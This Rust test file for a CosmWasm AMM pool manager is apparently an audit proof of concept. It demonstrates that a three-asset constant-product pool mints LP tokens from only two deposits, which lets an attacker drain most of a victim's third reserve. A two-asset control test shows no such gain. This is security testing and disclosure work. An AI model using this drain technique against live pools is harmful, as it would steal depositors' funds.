//! VLT-H2: a 3-asset ConstantProduct pool mints LP from only the first two deposits, so a
//! depositor of two assets can withdraw a pro-rata share of the third reserve.
use std::cell::RefCell;

use cosmwasm_std::{coin, Decimal};

use amm::fee::{Fee, PoolFee};
use amm::pool_manager::PoolType;
use common_testing::multi_test::stargate_mock::StargateMock;

use crate::tests::suite::TestingSuite;

fn pool_fees() -> PoolFee {
    let fee0 = Fee { share: Decimal::zero() };
    PoolFee {
        protocol_fee: fee0.clone(),
        swap_fee: Fee { share: Decimal::permille(3) },
        burn_fee: fee0,
        extra_fees: vec![],
    }
}

fn new_suite() -> TestingSuite {
    TestingSuite::default_with_balances(
        vec![
            coin(100_000_000u128, "uwhale".to_string()),
            coin(100_000_000u128, "uluna".to_string()),
            coin(100_000_000u128, "uusdc".to_string()),
            coin(10_000u128, "uusd".to_string()),
            coin(100_000u128, "uom".to_string()),
        ],
        StargateMock::new("uom".to_string(), "8888".to_string()),
    )
}

fn bal(suite: &mut TestingSuite, addr: &String, denom: &str) -> u128 {
    let out = RefCell::new(0u128);
    suite.query_balance(addr, denom.to_string(), |r| {
        *out.borrow_mut() = r.unwrap().amount.u128();
    });
    out.into_inner()
}

/// Attacker deposits only `uluna` + `uwhale`, withdraws, returns (luna, whale, usdc) deltas
/// (signed, as i128) for the attacker plus the LP minted.
fn attack(suite: &mut TestingSuite, pool_id: &str, attacker: &cosmwasm_std::Addr) -> (i128, i128, i128, u128) {
    let a = attacker.to_string();
    let lp_denom = suite.get_lp_denom(pool_id.to_string());
    let (l0, w0, u0) = (bal(suite, &a, "uluna"), bal(suite, &a, "uwhale"), bal(suite, &a, "uusdc"));
    suite.provide_liquidity(
        attacker, pool_id.to_string(), None, None, None, None,
        vec![coin(10_000_000, "uwhale"), coin(10_000_000, "uluna")],
        |r| { r.unwrap(); },
    );
    let lp = bal(suite, &a, &lp_denom);
    suite.withdraw_liquidity(attacker, pool_id.to_string(), vec![coin(lp, lp_denom.clone())], |r| { r.unwrap(); });
    let (l1, w1, u1) = (bal(suite, &a, "uluna"), bal(suite, &a, "uwhale"), bal(suite, &a, "uusdc"));
    (l1 as i128 - l0 as i128, w1 as i128 - w0 as i128, u1 as i128 - u0 as i128, lp)
}

#[test]
fn scsi_vlt_h2_three_asset_cp_pool_drains_third_reserve() {
    let mut suite = new_suite();
    let alice = suite.creator();
    let attacker = suite.senders[1].clone();
    let pool_id = "o.cp3";

    suite.instantiate_default().add_one_epoch().create_pool(
        &alice,
        vec!["uwhale".to_string(), "uluna".to_string(), "uusdc".to_string()],
        vec![6u8, 6u8, 6u8],
        pool_fees(),
        PoolType::ConstantProduct,
        Some("cp3".to_string()),
        vec![coin(1000, "uusd"), coin(8888, "uom")],
        |r| { r.unwrap(); },
    );
    // Victim provides 1M of each of the three assets.
    let al = alice.to_string();
    let usdc_alice_before = bal(&mut suite, &al, "uusdc");
    suite.provide_liquidity(
        &alice, pool_id.to_string(), None, None, None, None,
        vec![coin(1_000_000, "uwhale"), coin(1_000_000, "uluna"), coin(1_000_000, "uusdc")],
        |r| { r.unwrap(); },
    );

    let (dl, dw, du, lp) = attack(&mut suite, pool_id, &attacker);
    println!("3-asset CP pool: attacker LP minted {lp}; deltas uluna {dl}, uwhale {dw}, uusdc {du}");

    // Attacker deposited zero uusdc yet walked away with > 900_000 of Alice's 1_000_000 uusdc,
    // and lost (almost) nothing of the two assets it did deposit.
    assert!(du > 900_000, "attacker uusdc gain {du}");
    assert!(dl > -1_000 && dw > -1_000, "attacker A/B loss too high: {dl} {dw}");

    // Victim withdraws everything: lost > 90% of their uusdc deposit.
    let lp_denom = suite.get_lp_denom(pool_id.to_string());
    let alice_lp = bal(&mut suite, &al, &lp_denom);
    suite.withdraw_liquidity(&alice, pool_id.to_string(), vec![coin(alice_lp, lp_denom)], |r| { r.unwrap(); });
    let usdc_alice_after = bal(&mut suite, &al, "uusdc");
    let alice_usdc_loss = usdc_alice_before - usdc_alice_after;
    println!("victim uusdc loss after full withdrawal: {alice_usdc_loss} of 1_000_000 deposited");
    assert!(alice_usdc_loss > 900_000);
    assert_eq!(alice_usdc_loss as i128, du + {
        // the remainder is locked against MINIMUM_LIQUIDITY in the contract
        let pm = suite.pool_manager_addr.to_string();
        bal(&mut suite, &pm, "uusdc") as i128
    });
}

/// Control: identical attack on a normal 2-asset CP pool yields no profit.
#[test]
fn scsi_vlt_h2_control_two_asset_pool_no_profit() {
    let mut suite = new_suite();
    let alice = suite.creator();
    let attacker = suite.senders[1].clone();
    let pool_id = "o.cp2";
    suite.instantiate_default().add_one_epoch().create_pool(
        &alice,
        vec!["uwhale".to_string(), "uluna".to_string()],
        vec![6u8, 6u8],
        pool_fees(),
        PoolType::ConstantProduct,
        Some("cp2".to_string()),
        vec![coin(1000, "uusd"), coin(8888, "uom")],
        |r| { r.unwrap(); },
    );
    suite.provide_liquidity(
        &alice, pool_id.to_string(), None, None, None, None,
        vec![coin(1_000_000, "uwhale"), coin(1_000_000, "uluna")],
        |r| { r.unwrap(); },
    );
    let (dl, dw, du, lp) = attack(&mut suite, pool_id, &attacker);
    println!("2-asset CP pool (control): attacker LP {lp}; deltas uluna {dl}, uwhale {dw}, uusdc {du}");
    assert_eq!(du, 0);
    assert!(dl <= 0 && dw <= 0, "no profit expected: {dl} {dw}");
}
